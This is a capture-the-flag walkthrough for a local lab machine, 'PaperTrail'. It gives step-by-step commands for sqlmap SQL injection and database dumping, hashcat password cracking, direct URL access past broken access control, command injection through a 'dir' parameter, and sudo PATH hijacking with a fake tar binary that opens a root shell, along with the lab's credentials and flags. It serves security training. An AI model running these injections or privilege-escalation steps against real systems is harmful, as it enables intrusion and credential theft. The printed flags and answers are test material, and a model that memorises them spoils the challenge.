# PaperTrail CTF Walkthrough

## Overview
This CTF machine has 6 stages leading to two flags:
- **User Flag**: `FLAG{papertrail_user_XXXXXXXX}`
- **Root Flag**: `FLAG{papertrail_root_YYYYYYYY}`

## Stage 1: SQL Injection at Login

**Target**: `http://localhost:8080`

1. Visit the website - it redirects to the login page
2. The login form is vulnerable to SQL injection
3. Use SQLMap to automatically detect and exploit the vulnerability:

### **Step 1: Detect Databases**
```bash
sqlmap -u http://localhost:8080/login.php --forms --data="username=admin&password=test" --batch --dbs
```
**Expected Output:**
```
available databases [2]:
[*] information_schema
[*] papertrail
```

### **Step 2: Enumerate Tables**
```bash
sqlmap -u http://localhost:8080/login.php --forms --data="username=admin&password=test" --batch -D papertrail --tables
```
**Expected Output:**
```
Database: papertrail
[1 table]
+-------+
| users |
+-------+
```

### **Step 3: Get Table Structure**
```bash
sqlmap -u http://localhost:8080/login.php --forms --data="username=admin&password=test" --batch -D papertrail -T users --columns
```
**Expected Output:**
```
Database: papertrail
Table: users
[4 columns]
+---------------+--------------+
| Column        | Type         |
+---------------+--------------+
| id            | int(11)      |
| password_hash | varchar(255) |
| role          | varchar(16)  |
| username      | varchar(64)  |
+---------------+--------------+
```

### **Step 4: Dump User Data**
```bash
sqlmap -u http://localhost:8080/login.php --forms --data="username=admin&password=test" --batch -D papertrail -T users --dump
```
**Expected Output:**
```
Database: papertrail
Table: users
[2 entries]
+----+----------+--------------------------------------------------------------+-------+
| id | username | password_hash                                                | role  |
+----+----------+--------------------------------------------------------------+-------+
| 1  | admin    | $2y$10$kCRHm8woNk585OYFoC82geLwIIHA5Ripku31vC2myXwwaWp3UPz4G | admin |
| 2  | user     | 2a724b1624ce93c6858193831a67d46d                             | user  |
+----+----------+--------------------------------------------------------------+-------+
```

4. This reveals the password hashes:
   - `admin`: `$2y$10$kCRHm8woNk585OYFoC82geLwIIHA5Ripku31vC2myXwwaWp3UPz4G` (bcrypt)
   - `user`: `2a724b1624ce93c6858193831a67d46d` (MD5)

## Stage 2: Password Cracking

1. The `user` account uses weak MD5 hashing
2. Crack the MD5 hash `2a724b1624ce93c6858193831a67d46d`:
   ```bash
   echo "2a724b1624ce93c6858193831a67d46d" > hash.txt
   hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt
   ```
3. The password is: `lausurpadora`
4. Login with: `user` / `lausurpadora`

## Stage 3: Broken Access Control

1. After logging in as `user`, notice the dashboard doesn't show the "Files" link
2. The Files link is only visible for admin users
3. However, the access control is broken - we can directly access `/files.php`
4. Navigate to: `http://localhost:8080/files.php`
5. We get access to the file manager despite being a regular user

## Stage 4: Command Injection

1. In the file manager, we can browse directories
2. The `dir` parameter is vulnerable to command injection
3. Try to read the backup config file:
   ```
   http://localhost:8080/files.php?dir=/var/www/html; cat config.php.bak
   ```
4. This reveals SSH credentials:
   ```php
   <?php
   // backup config - intentionally insecure for CTF
   $ssh_user = 'ctfuser';
   $ssh_pass = '06HwkD78Zb';
   ?>
   ```

## Stage 5: SSH Access & User Flag

1. SSH into the container using the discovered credentials:
   ```bash
   ssh ctfuser@localhost -p 2222
   # Password: 06HwkD78Zb
   ```
2. Look for the user flag:
   ```bash
   ls -la /home/ctfuser/
   cat /home/ctfuser/user_flag.txt
   ```
3. **User Flag Found**: `FLAG{papertrail_user_7K9mN2pQ}`

## Stage 6: Privilege Escalation & Root Flag

1. Check what we can run with sudo:
   ```bash
   sudo -l
   ```
2. Output shows:
   ```
   User ctfuser may run the following commands on localhost:
       (root) NOPASSWD: /usr/local/bin/backup.sh
   ```
3. Examine the backup script:
   ```bash
   cat /usr/local/bin/backup.sh
   ```
4. The script calls `tar` without absolute path and sources `$HOME/.profile`
5. We can exploit this by creating a malicious `tar` binary in our PATH
6. Create a malicious tar script:
   ```bash
   echo '#!/bin/bash' > /tmp/tar
   echo '/bin/bash' >> /tmp/tar
   chmod +x /tmp/tar
   ```
7. Modify PATH to include `/tmp`:
   ```bash
   export PATH=/tmp:$PATH
   ```
8. Run the backup script with sudo:
   ```bash
   sudo /usr/local/bin/backup.sh /tmp
   ```
9. This gives us a root shell!
10. Get the root flag:
    ```bash
    cat /root/root_flag.txt
    ```
11. **Root Flag Found**: `FLAG{papertrail_root_X8vR3wE5}`

## Summary

**Vulnerabilities Exploited:**
1. SQL Injection in login form
2. Weak password hashing (MD5)
3. Broken access control
4. Command injection in file manager
5. Information disclosure (backup config)
6. Privilege escalation via PATH manipulation

**Flags Captured:**
- User Flag: `FLAG{papertrail_user_7K9mN2pQ}`
- Root Flag: `FLAG{papertrail_root_X8vR3wE5}`

This CTF demonstrates a realistic attack chain from web application vulnerabilities to system compromise, highlighting the importance of proper input validation, access controls, and secure coding practices.
